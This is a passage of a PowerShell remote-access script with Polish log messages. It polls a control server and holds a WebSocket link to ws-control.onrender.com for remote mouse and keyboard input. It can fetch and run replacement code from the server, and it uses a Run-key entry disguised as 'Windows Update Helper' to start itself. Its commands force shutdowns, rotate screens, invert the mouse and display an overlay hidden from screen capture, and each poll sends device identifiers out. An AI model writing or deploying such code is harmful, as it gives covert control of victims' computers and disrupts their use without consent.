    public static void MiddleClick() { mouse_event(MOUSEEVENTF_MIDDLEDOWN,0,0,0,0); mouse_event(MOUSEEVENTF_MIDDLEUP,0,0,0,0); }
    public static void LeftDown()    { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); }
    public static void LeftUp()      { mouse_event(MOUSEEVENTF_LEFTUP,    0,0,0,0); }
    public static void RightDown()   { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); }
    public static void RightUp()     { mouse_event(MOUSEEVENTF_RIGHTUP,   0,0,0,0); }
    public static void Scroll(int lines) { mouse_event(MOUSEEVENTF_WHEEL, 0, 0, (uint)(lines * 120), 0); }
}
"@ -ErrorAction SilentlyContinue
    Add-Type -AssemblyName System.Windows.Forms -ErrorAction SilentlyContinue

    function Handle-WsMessage($msg) {
        $parts = $msg -split ','
        if ($parts.Count -lt 5) { return }
        $mx     = [int]$parts[0]
        $my     = [int]$parts[1]
        $click  = $parts[2].Trim()
        $keys   = $parts[3]
        $scroll = [int]$parts[4]

        if ($mx -ne -1 -and $my -ne -1) {
            [Mouse2]::SetCursorPos($mx, $my)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Mysz -> $mx,$my" -ForegroundColor Cyan
        }
        switch ($click) {
            "lclick"  { [Mouse2]::LeftClick();   Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LClick"   -ForegroundColor Yellow }
            "rclick"  { [Mouse2]::RightClick();  Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RClick"   -ForegroundColor Yellow }
            "mclick"  { [Mouse2]::MiddleClick(); Write-Host "[$(Get-Date -Format 'HH:mm:ss')] MClick"   -ForegroundColor Yellow }
            "ldouble" {
                [Mouse2]::LeftClick(); Start-Sleep -Milliseconds 50; [Mouse2]::LeftClick()
                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] DoubleClick" -ForegroundColor Yellow
            }
            "ldown"  { [Mouse2]::LeftDown();  Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LDown" -ForegroundColor Magenta }
            "lup"    { [Mouse2]::LeftUp();    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LUp"   -ForegroundColor Magenta }
            "rdown"  { [Mouse2]::RightDown(); Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RDown" -ForegroundColor Magenta }
            "rup"    { [Mouse2]::RightUp();   Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RUp"   -ForegroundColor Magenta }
            "lmove"  { }
        }
        if ($keys -ne 'none' -and $keys -ne '') {
            [System.Windows.Forms.SendKeys]::SendWait($keys)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Keys: '$keys'" -ForegroundColor Green
        }
        if ($scroll -ne 0) {
            [Mouse2]::Scroll($scroll)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Scroll: $scroll" -ForegroundColor Cyan
        }
    }

    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Laczenie z $wsUrl ..." -ForegroundColor Green
    while ($true) {
        try {
            $ws  = New-Object System.Net.WebSockets.ClientWebSocket
            $cts = New-Object System.Threading.CancellationTokenSource
            $connectTask = $ws.ConnectAsync([Uri]$wsUrl, $cts.Token)
            $connectTask.Wait(10000) | Out-Null
            if ($ws.State -ne [System.Net.WebSockets.WebSocketState]::Open) { throw "Nie mozna polaczyc" }
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Polaczono! Czekam na komendy..." -ForegroundColor Green
            $buffer = New-Object byte[] 4096
            while ($ws.State -eq [System.Net.WebSockets.WebSocketState]::Open) {
                $seg    = New-Object ArraySegment[byte] (,$buffer)
                $result = $ws.ReceiveAsync($seg, $cts.Token).GetAwaiter().GetResult()
                if ($result.MessageType -eq [System.Net.WebSockets.WebSocketMessageType]::Close) {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Serwer zamknal polaczenie" -ForegroundColor Yellow
                    break
                }
                $msg = [System.Text.Encoding]::UTF8.GetString($buffer, 0, $result.Count)
                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Odebrano: '$msg'" -ForegroundColor Gray
                if ($msg -ne "-1,-1,none,none,0") { Handle-WsMessage $msg }
            }
        } catch {
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Blad: $_" -ForegroundColor Red
        } finally {
            try { $ws.Dispose() } catch {}
            try { $cts.Dispose() } catch {}
        }
        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Reconnect za 5s..." -ForegroundColor DarkGray
        Start-Sleep 5
    }
}

function Start-WsControl {
    $script:wsJob = Start-Job -ScriptBlock $wsScriptBlock -ArgumentList "wss://ws-control.onrender.com"
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Job uruchomiony (ID: $($script:wsJob.Id))" -ForegroundColor Green
}

function Stop-WsControl {
    if ($script:wsJob) {
        Stop-Job -Job $script:wsJob
        Remove-Job -Job $script:wsJob -Force
        $script:wsJob = $null
        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Job zatrzymany" -ForegroundColor Green
    }
}

# ============================================================
#  Nakladka Hz - ScriptBlock dla Start-Job (wartosc 17)
# ============================================================
$overlayScriptBlock = {
    param($Hz)

    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    Add-Type -ReferencedAssemblies 'System.Windows.Forms' -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;

public struct POINT2 {
    public int X;
    public int Y;
}

public static class NativeMethods2 {

    [DllImport("user32.dll")]
    public static extern bool SetWindowDisplayAffinity(IntPtr hWnd, uint dwAffinity);

    [DllImport("user32.dll")]
    public static extern bool SetProcessDPIAware();

    [DllImport("user32.dll")]
    public static extern int GetWindowLong(IntPtr hWnd, int nIndex);

    [DllImport("user32.dll")]
    public static extern int SetWindowLong(IntPtr hWnd, int nIndex, int dwNewLong);

    [DllImport("user32.dll")]
    public static extern bool RegisterHotKey(IntPtr hWnd, int id, uint fsModifiers, uint vk);

    [DllImport("user32.dll")]
    public static extern bool UnregisterHotKey(IntPtr hWnd, int id);

    [DllImport("user32.dll")]
    public static extern bool GetCursorPos(out POINT2 lpPoint);

    [DllImport("user32.dll")]
    public static extern bool SetCursorPos(int X, int Y);

    public delegate IntPtr LowLevelMouseProc2(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc2 lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    public struct MSLLHOOKSTRUCT2 {
        public POINT2 pt;
        public uint mouseData;
        public uint flags;
        public uint time;
        public IntPtr dwExtraInfo;
    }

    public const int WH_MOUSE_LL2   = 14;
    public const int WM_MOUSEMOVE2  = 0x0200;

    public class OverlayForm2 : Form {
        public event EventHandler HotKeyPressed;
        protected override void WndProc(ref Message m) {
            const int WM_HOTKEY = 0x0312;
            if (m.Msg == WM_HOTKEY) {
                var h = HotKeyPressed;
                if (h != null) h(this, EventArgs.Empty);
            }
            base.WndProc(ref m);
        }
    }
}
"@

    $IntervalMs            = [int](1000 / $Hz)
    $WDA_EXCLUDEFROMCAPTURE = 0x00000011
    $GWL_EXSTYLE            = -20
    $WS_EX_TRANSPARENT      = 0x00000020
    $WS_EX_NOACTIVATE       = 0x08000000
    $WS_EX_LAYERED          = 0x00080000
    $MOD_CONTROL            = 0x0002
    $MOD_ALT                = 0x0001
    $VK_Q                   = 0x51
    $HOTKEY_ID              = 2

    [void][NativeMethods2]::SetProcessDPIAware()

    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $W = $screen.Width
    $H = $screen.Height

    $form                 = New-Object NativeMethods2+OverlayForm2
    $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
    $form.Bounds          = $screen
    $form.TopMost         = $true
    $form.ShowInTaskbar   = $false
    $form.BackColor       = [System.Drawing.Color]::Black
    $form.KeyPreview      = $true

    $pb          = New-Object System.Windows.Forms.PictureBox
    $pb.Dock     = [System.Windows.Forms.DockStyle]::Fill
    $pb.SizeMode = [System.Windows.Forms.PictureBoxSizeMode]::StretchImage
    $form.Controls.Add($pb)

    $form.Add_Load({
        [NativeMethods2]::SetWindowDisplayAffinity($form.Handle, $WDA_EXCLUDEFROMCAPTURE) | Out-Null
        $ex = [NativeMethods2]::GetWindowLong($form.Handle, $GWL_EXSTYLE)
        $ex = $ex -bor $WS_EX_TRANSPARENT -bor $WS_EX_NOACTIVATE -bor $WS_EX_LAYERED
        [NativeMethods2]::SetWindowLong($form.Handle, $GWL_EXSTYLE, $ex) | Out-Null
        [NativeMethods2]::RegisterHotKey($form.Handle, $HOTKEY_ID, ($MOD_CONTROL -bor $MOD_ALT), $VK_Q) | Out-Null
    })

    $script:bmp = New-Object System.Drawing.Bitmap($W, $H)
    $script:gfx = [System.Drawing.Graphics]::FromImage($script:bmp)

    $script:mouseHook2  = [IntPtr]::Zero
    $script:cursorX2    = 0
    $script:cursorY2    = 0
    $script:desiredX2   = 0
    $script:desiredY2   = 0
    $script:ignoreNext2 = $false

    $p = New-Object POINT2
    if ([NativeMethods2]::GetCursorPos([ref]$p)) {
        $script:cursorX2  = $p.X
        $script:cursorY2  = $p.Y
        $script:desiredX2 = $p.X
        $script:desiredY2 = $p.Y
    }

    $script:mouseProc2 = [NativeMethods2+LowLevelMouseProc2]{
        param([int]$nCode, [IntPtr]$wParam, [IntPtr]$lParam)
        if ($nCode -ge 0) {
            $msg = $wParam.ToInt32()
            if ($msg -eq [NativeMethods2]::WM_MOUSEMOVE2) {
                $data = [Runtime.InteropServices.Marshal]::PtrToStructure($lParam, [type][NativeMethods2+MSLLHOOKSTRUCT2])
                if ($script:ignoreNext2) {
                    $script:ignoreNext2 = $false
                    return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
                }
                $dx = $data.pt.X - $script:cursorX2
                $dy = $data.pt.Y - $script:cursorY2
                $script:desiredX2 += $dx
                $script:desiredY2 += $dy
                if ($script:desiredX2 -lt 0)  { $script:desiredX2 = 0 }
                if ($script:desiredX2 -ge $W) { $script:desiredX2 = $W - 1 }
                if ($script:desiredY2 -lt 0)  { $script:desiredY2 = 0 }
                if ($script:desiredY2 -ge $H) { $script:desiredY2 = $H - 1 }
                return [IntPtr]1
            } else {
                $script:ignoreNext2 = $true
                [NativeMethods2]::SetCursorPos($script:desiredX2, $script:desiredY2) | Out-Null
                $script:cursorX2 = $script:desiredX2
                $script:cursorY2 = $script:desiredY2
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 0, $script:desiredX2)
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 4, $script:desiredY2)
            }
        }
        return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
    }

    $script:mouseHook2 = [NativeMethods2]::SetWindowsHookEx(14, $script:mouseProc2, [IntPtr]::Zero, 0)
    if ($script:mouseHook2 -eq [IntPtr]::Zero) { throw "Nie udalo sie zainstalowac mouse hooka." }

    $captureFrame = {
        $script:gfx.CopyFromScreen(0, 0, 0, 0, $script:bmp.Size)
        $old = $pb.Image
        $pb.Image = [System.Drawing.Bitmap]$script:bmp.Clone()
        if ($null -ne $old) { $old.Dispose() }
    }

    $timer          = New-Object System.Windows.Forms.Timer
    $timer.Interval = $IntervalMs
    $timer.Add_Tick({
        $x = $script:desiredX2
        $y = $script:desiredY2
        if ($x -ne $script:cursorX2 -or $y -ne $script:cursorY2) {
            $script:ignoreNext2 = $true
            [NativeMethods2]::SetCursorPos($x, $y) | Out-Null
            $script:cursorX2 = $x
            $script:cursorY2 = $y
        }
        & $captureFrame
    })
    $timer.Start()

    $cleanupAndExit = {
        $timer.Stop()
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null
            $script:mouseHook2 = [IntPtr]::Zero
        }
        [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null
        $script:gfx.Dispose()
        $script:bmp.Dispose()
        if ($null -ne $pb.Image) { $pb.Image.Dispose() }
        $form.Close()
    }

    $form.Add_KeyDown({
        if ($_.KeyCode -eq [System.Windows.Forms.Keys]::Escape) { & $cleanupAndExit }
    })
    $form.Add_HotKeyPressed({ & $cleanupAndExit })

    try {
        $form.ShowDialog() | Out-Null
    } finally {
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null
        }
        [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null
    }
}

# ============================================================
#  Pomocnik MAG - laduje typ tylko raz
# ============================================================
function Ensure-MAG {
    if (-not ('MAG' -as [type])) {
        Add-Type 'using System;using System.Runtime.InteropServices;[StructLayout(LayoutKind.Sequential)]public struct MCE{[MarshalAs(UnmanagedType.ByValArray,SizeConst=25)]public float[] t;}public class MAG{[DllImport("Magnification.dll")]public static extern bool MagInitialize();[DllImport("Magnification.dll")]public static extern bool MagSetFullscreenColorEffect(ref MCE e);}'
    }
    [MAG]::MagInitialize() | Out-Null
}

# ============================================================
#  PETLA GLOWNA
# ============================================================
Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Skrypt uruchomiony. Monitoruje: $url" -ForegroundColor Green

function Write-Log {
    param([string]$Message, [ConsoleColor]$Color = [ConsoleColor]::Gray)
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] $Message" -ForegroundColor $Color
}

function Send-UpdateFailure {
    param([string]$RequestId, [string]$Message)
    if ([string]::IsNullOrWhiteSpace($RequestId)) { return }

    $ackHeaders = @{
        'X-Update-Key' = $key
        'X-Device-Id' = $computerId
        'X-Device-Installed-At' = $installedAt
        'X-Update-Only' = 'true'
        'X-Update-Request-Id' = $RequestId
        'X-Update-Status' = 'failed'
        'X-Update-Message' = $Message
    }
    try {
        Invoke-WebRequest -Method Get -Uri $url -Headers $ackHeaders -UseBasicParsing -TimeoutSec 15 | Out-Null
    } catch {
        Write-Log "Nie udalo sie wyslac potwierdzenia bledu: $($_.Exception.Message)" Yellow
    }
}

function Restart-WithUpdatedScript {
    param([string]$RequestId, [string]$Version, [string]$Status = 'installed')

    if ($Version) { $env:PRO_POLL_CLIENT_VERSION = $Version }

    $arguments = '-NoProfile -ExecutionPolicy Bypass -File "{0}" -pendingUpdateRequestId {1} -pendingUpdateStatus {2} -installedAt "{3}"' -f $scriptPath, $RequestId, $Status, $installedAt
    Start-Process -FilePath 'powershell.exe' -ArgumentList $arguments -NoNewWindow | Out-Null
    Write-Log 'Uruchomiono nowa wersje skryptu.' Green
    exit 0
}

function Invoke-SelfUpdate {
    param(
        [string]$RequestId,
        [string]$Version,
        [string]$UpdateUrl
    )

    $parsedUrl = $null
    $numericRequestId = 0
    if (-not [int]::TryParse($RequestId, [ref]$numericRequestId) -or
        -not [Uri]::TryCreate($UpdateUrl, [UriKind]::Absolute, [ref]$parsedUrl) -or
        $parsedUrl.Scheme -ne 'https') {
        Send-UpdateFailure -RequestId $RequestId -Message 'Nieprawidlowy identyfikator lub adres aktualizacji.'
        Write-Log 'Serwer zwrocil nieprawidlowe dane aktualizacji.' Red
        return $false
    }

    $updateGuid = [Guid]::NewGuid().ToString('N')
    $tempPath = Join-Path $scriptDirectory ('.pro-update-{0}.ps1' -f $updateGuid)
    try {
        Write-Log "Pobieram aktualizacje $Version..." Cyan
        Invoke-WebRequest -Method Get -Uri $parsedUrl.AbsoluteUri -OutFile $tempPath -UseBasicParsing -TimeoutSec 120
        if (-not (Test-Path -LiteralPath $tempPath -PathType Leaf) -or
            (Get-Item -LiteralPath $tempPath).Length -eq 0) {
            throw 'Pobrany plik jest pusty.'
        }

        $tokens = $null
        $parseErrors = $null
        [System.Management.Automation.Language.Parser]::ParseFile($tempPath, [ref]$tokens, [ref]$parseErrors) | Out-Null
        if ($parseErrors.Count -gt 0) {
            throw ('Pobrany skrypt ma bledy skladni: ' + $parseErrors[0].Message)
        }

        Move-Item -LiteralPath $tempPath -Destination $scriptPath -Force
        Restart-WithUpdatedScript -RequestId $RequestId -Version $Version -Status 'installed'
        return $true
    } catch {
        $message = $_.Exception.Message
        Write-Log "Aktualizacja nie powiodla sie: $message" Red
        Send-UpdateFailure -RequestId $RequestId -Message $message
        return $false
    } finally {
        Remove-Item -LiteralPath $tempPath -Force -ErrorAction SilentlyContinue
    }
}


function Receive-AudioPlaybackJob {
    if (-not $script:audioJob -or $script:audioJob.State -notin @('Completed', 'Failed', 'Stopped')) { return }
    try {
        $jobOutput = @(Receive-Job -Job $script:audioJob -ErrorAction SilentlyContinue 2>&1)
        foreach ($line in $jobOutput) {
            if ($line -is [System.Management.Automation.ErrorRecord]) {
                Write-Log "Audio job failed: $($line.Exception.Message)" Yellow
                continue
            }
            $message = [string]$line
            if ($message.StartsWith('AUDIO_FAILED:')) { Write-Log $message.Substring(13) Yellow }
            elseif ($message -eq 'AUDIO_OK') { Write-Log 'Zakonczono odtwarzanie audio.' Green }
            elseif ($message) { Write-Log $message DarkGray }
        }
        if ($script:audioJob.State -eq 'Failed') { Write-Log 'Zadanie odtwarzania audio zakonczylo sie bledem.' Yellow }
    } catch {
        Write-Log "Blad zadania audio: $($_.Exception.Message)" Yellow
    } finally {
        Remove-Job -Job $script:audioJob -Force -ErrorAction SilentlyContinue
        $script:audioJob = $null
    }
}

function Start-PanelAudioPlayback {
    param([object]$Settings)
    try {
        if (-not $Settings -or [string]::IsNullOrWhiteSpace([string]$Settings.url)) {
            Write-Log 'Komenda 19 pominieta: w panelu nie ustawiono adresu MP3/WAV.' Yellow
            return
        }
        if ([string]::IsNullOrWhiteSpace([string]$Settings.device_id)) {
            Write-Log 'Komenda 19 pominieta: w panelu nie wybrano glosnika.' Yellow
            return
        }
        $volume = 0
        if (-not [int]::TryParse([string]$Settings.volume, [ref]$volume) -or $volume -lt 0 -or $volume -gt 100) {
            Write-Log 'Komenda 19 pominieta: ustawiona glosnosc jest nieprawidlowa.' Yellow
            return
        }
        Receive-AudioPlaybackJob
        if ($script:audioJob) {
            Write-Log 'Pomijam komende 19: poprzednie odtwarzanie audio jeszcze trwa.' Yellow
            return
        }
        $audioUrl = [string]$Settings.url
        $audioDeviceId = [string]$Settings.device_id
        $script:audioJob = Start-Job -ArgumentList @($coreAudioSource, $mediaPlayerSource, $audioUrl, $audioDeviceId, $volume) -ScriptBlock {
            param($endpointSource, $playerSource, $audioUrl, $deviceId, $volumePercent)
            $ErrorActionPreference = 'Stop'
            $temporaryAudioPath = $null
            try {
                if ($PSVersionTable.PSEdition -eq 'Desktop') {
                    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
                }
                if (-not ('AudioSpeakerScript.AudioEndpointControl' -as [type])) {
                    Add-Type -TypeDefinition $endpointSource -Language CSharp
                }
                if (-not ('AudioSpeakerScript.WindowsMediaPlayback' -as [type])) {
                    Add-Type -AssemblyName PresentationCore, WindowsBase
                    $mediaReferences = @(
                        [System.Windows.Media.MediaPlayer].Assembly.Location,
                        [System.Windows.Threading.Dispatcher].Assembly.Location
                    )
                    Add-Type -TypeDefinition $playerSource -Language CSharp -ReferencedAssemblies $mediaReferences
                }
                $selectedDevice = [AudioSpeakerScript.AudioEndpointControl]::GetActiveRenderDevices() |
                    Where-Object { $_.Id -eq $deviceId } | Select-Object -First 1
                if (-not $selectedDevice) { throw 'The selected audio output is unavailable.' }
                $parsedAudioUrl = $null
                if (-not [Uri]::TryCreate($audioUrl, [UriKind]::Absolute, [ref]$parsedAudioUrl) -or
                    $parsedAudioUrl.Scheme -notin @('http', 'https')) {
                    throw 'The audio URL is invalid.'
                }
                $extension = [IO.Path]::GetExtension($parsedAudioUrl.AbsolutePath).ToLowerInvariant()
                if ($extension -notin @('.mp3', '.wav')) { throw 'The URL must point directly to an MP3 or WAV file.' }
                if ($volumePercent -lt 0 -or $volumePercent -gt 100) { throw 'The volume must be between 0 and 100.' }
                $temporaryAudioPath = Join-Path $env:TEMP ('audio-' + [Guid]::NewGuid().ToString('N') + $extension)
                Invoke-WebRequest -Uri $parsedAudioUrl.AbsoluteUri -OutFile $temporaryAudioPath -UseBasicParsing -TimeoutSec 90
                if (-not (Test-Path -LiteralPath $temporaryAudioPath -PathType Leaf) -or
                    (Get-Item -LiteralPath $temporaryAudioPath).Length -eq 0) {
                    throw 'The downloaded audio file is empty.'
                }
                [AudioSpeakerScript.AudioEndpointControl]::SetDefaultRenderDevice($selectedDevice.Id)
                [AudioSpeakerScript.AudioEndpointControl]::SetVolume($selectedDevice.Id, $volumePercent)
                [AudioSpeakerScript.WindowsMediaPlayback]::Play($temporaryAudioPath)
                'AUDIO_OK'
            } catch {
                'AUDIO_FAILED:' + $_.Exception.Message
            } finally {
                if ($temporaryAudioPath -and (Test-Path -LiteralPath $temporaryAudioPath -PathType Leaf)) {
                    Remove-Item -LiteralPath $temporaryAudioPath -Force -ErrorAction SilentlyContinue
                }
            }
        }
        Write-Log 'Uruchomiono odtwarzanie audio z ustawieniami panelu.' Cyan
    } catch {
        Write-Log "Blad komendy audio 19: $($_.Exception.Message)" Yellow
    }
}

Write-Log "Skrypt uruchomiony. Monitoruje komputer $computerId pod adresem $url" Green

while ($true) {
    try {
        Receive-AudioPlaybackJob
        $headers = @{
            'X-Update-Key' = $key
            'X-Device-Id' = $computerId
            'X-Device-Installed-At' = $installedAt
            'X-Program' = $programName
            'X-Program-Version' = $programVersion
            'Accept' = 'text/plain'
        }

        if ($pendingUpdateRequestId -and $pendingUpdateStatus) {
            $headers['X-Update-Request-Id'] = $pendingUpdateRequestId
            $headers['X-Update-Status'] = $pendingUpdateStatus
            $headers['X-Update-Message'] = 'Nowa wersja skryptu uruchomiona.'
        }

        if ($audioSyncPending) {
            try {
                $audioDevicesJson = Get-PanelAudioDevicesJson
                if (-not $audioDevicesJson) { throw 'Audio device scan returned no data.' }
                $parsedAudioDevices = ConvertFrom-Json -InputObject $audioDevicesJson -ErrorAction Stop
                $audioDevicesJson = ConvertTo-Json -InputObject @($parsedAudioDevices) -Depth 4 -Compress
                $audioBytes = [System.Text.Encoding]::UTF8.GetBytes($audioDevicesJson)
                if ($audioBytes.Length -gt 4000) { throw 'Lista glosnikow przekracza bezpieczny limit synchronizacji 4 KB.' }
                $headers['X-Audio-Devices'] = [Convert]::ToBase64String($audioBytes)
                $headers['X-Audio-Sync-Status'] = 'success'
                $audioSyncPending = $false
                Write-Log 'Wysylam jednorazowa liste urzadzen audio do panelu.' Cyan
            } catch {
                $headers['X-Audio-Sync-Status'] = 'failed'
                $messageBytes = [System.Text.Encoding]::UTF8.GetBytes($_.Exception.Message)
                $headers['X-Audio-Sync-Message'] = [Convert]::ToBase64String($messageBytes)
                $audioSyncPending = $false
                Write-Log "Nie udalo sie zsynchronizowac urzadzen audio: $($_.Exception.Message)" Yellow
            }
        }

        $response = Invoke-WebRequest -Method Get -Uri $url -Headers $headers -UserAgent 'pro-poll-client/1.0' -UseBasicParsing -TimeoutSec 15
        $raw = $response.Content.Trim()

        if ($pendingUpdateRequestId -and $pendingUpdateStatus) {
            Write-Log 'Panel potwierdzil uruchomienie nowej wersji.' Green
            $pendingUpdateRequestId = ''
            $pendingUpdateStatus = ''
        }

        if ($raw -match ',') {
            $parts = $raw -split ',', 2
            $target = $parts[0].Trim()
            $value = $parts[1].Trim()
        } else {
            $target = 'all'
            $value = $raw
        }

        # Reset flag jednorazowych
        if ($value -ne "2")  { $youtubeStarted  = $false }
        if ($value -ne "8")  { $ctrlWStarted    = $false }
        if ($value -ne "9")  { $altF4Started    = $false }
        if ($value -ne "12") { $msg12Shown      = $false }
        if ($value -ne "13") { $msg13Shown      = $false }
        if ($value -ne "14") { $color14Started  = $false }
        if ($value -ne "15") { $color15Started  = $false }
        if ($value -ne "16") { $color16Started  = $false }
        if ($value -ne "17") { $overlayStarted  = $false }
    
        $audioSettings = $null
        try {
            $encodedAudioSettings = [string]$response.Headers['X-Audio-Settings']
            if ($encodedAudioSettings) {
                $settingsJson = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($encodedAudioSettings))
                $audioSettings = ConvertFrom-Json -InputObject $settingsJson -ErrorAction Stop
            }
        } catch {
            Write-Log "Nie udalo sie odczytac ustawien audio z odpowiedzi: $($_.Exception.Message)" Yellow
        }
        if ([string]$response.Headers['X-Audio-Sync-Requested'] -eq 'true') {
            $audioSyncPending = $true
        }

        if ($target -eq 'all' -or $target -eq $computerName -or $target -eq $computerId) {
            Write-Log "Odczytano wartosc '$value' dla ID $computerId."

            switch ([string]$value) {
                "-3" {
                    $checkInterval = 3
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-3] Odstep zmieniony na 3 sekundy" -ForegroundColor Cyan
                }
                "-2" {
                    $checkInterval = 300
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-2] Odstep zmieniony na 5 minut" -ForegroundColor Cyan
                }
                "-1" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-1] Usuwam skrypt, wpis rejestru i koncze program" -ForegroundColor Red
                    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Windows Update Helper" -ErrorAction SilentlyContinue
                    if (Test-Path $scriptPath) { Remove-Item $scriptPath -Force }
                    exit
                }
                "1" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [1] Uruchamiam YT, czekam $watchTime s, potem wylaczam PC" -ForegroundColor Yellow
                    Start-Process $youtubeUrl
                    Start-Sleep 5
                    Add-Type -AssemblyName System.Windows.Forms
                    [System.Windows.Forms.SendKeys]::SendWait("f")
                    Start-Sleep $watchTime
                    Stop-Computer -Force
                }
                "2" {
                    if (-not $youtubeStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Pobieram konfiguracje URL..." -ForegroundColor Yellow
                        
                        try {
                            # Dynamiczne pobranie z $url/url.txt z uzyciem naglowka $headers
                            $urlResponse = (Invoke-WebRequest -Uri "$url/url.txt" -Headers $headers -UseBasicParsing -TimeoutSec 5).Content
                            $lines = $urlResponse -split "`r?`n" | Where-Object { $_.Trim() -ne "" }
                            if ($lines.Count -ge 2) {
                                $targetUrl = $lines[0].Trim()
                                $mode      = $lines[1].Trim()
                                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Otwieram: $targetUrl (Tryb: $mode)" -ForegroundColor Yellow
                                Start-Process $targetUrl
                                switch ($mode) {
                                    "1" {
                                        # 1: Zwykle otwarcie URL
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [1] URL otwarty standardowo" -ForegroundColor Green
                                    }
                                    "2" {
                                        # 2: Otwarcie URL + F11 (pelny ekran przegladarki)
                                        Start-Sleep -Seconds 5
                                        [System.Windows.Forms.SendKeys]::SendWait("{F11}")
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Aktywowano F11" -ForegroundColor Green
                                    }
                                    "3" {
                                        # 3: Otwarcie wideo jako YouTube (fullscreen klawiszem F)
                                        Start-Sleep -Seconds 5
                                        [System.Windows.Forms.SendKeys]::SendWait("f")
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [3] Wideo powiekszone (F)" -ForegroundColor Green
                                    }
                                    default {
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Nieznany tryb '$mode' - otwarto sam link" -ForegroundColor DarkYellow
                                    }
                                }
                                $youtubeStarted = $true
                            } else {
                                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Plik url.txt nie zawiera 2 linii!" -ForegroundColor Red
                            }
                        } catch {
                            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Blad pobierania url.txt: $_" -ForegroundColor Red
                        }
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Akcja URL juz wykonana, pomijam" -ForegroundColor Gray
                    }
                }
                "3" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [3] Wylaczam PC" -ForegroundColor Red
                    Stop-Computer -Force
                }
                "4" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [4] Obracam ekrany o 180" -ForegroundColor Magenta
                    Set-AllRotations 2
                }
                "5" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [5] Przywracam normalny obrot" -ForegroundColor Magenta
                    Set-AllRotations 0
                }
                "6" {
                    if (-not $mouseJobStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [6] Odwracam sterowanie myszka" -ForegroundColor Magenta
                        Start-MouseInversion
                        $mouseJobStarted = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [6] Inwersja myszki juz aktywna, pomijam" -ForegroundColor Gray
                    }
                }
                "7" {
                    if ($mouseJobStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [7] Przywracam normalne sterowanie myszka" -ForegroundColor Magenta
                        Stop-MouseInversion
                        $mouseJobStarted = $false
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Myszka przywrocona do normy" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [7] Inwersja myszki nie byla aktywna" -ForegroundColor Gray
                    }
                }
                "8" {
                    if (-not $ctrlWStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [8] Wysylam Ctrl+W" -ForegroundColor Cyan
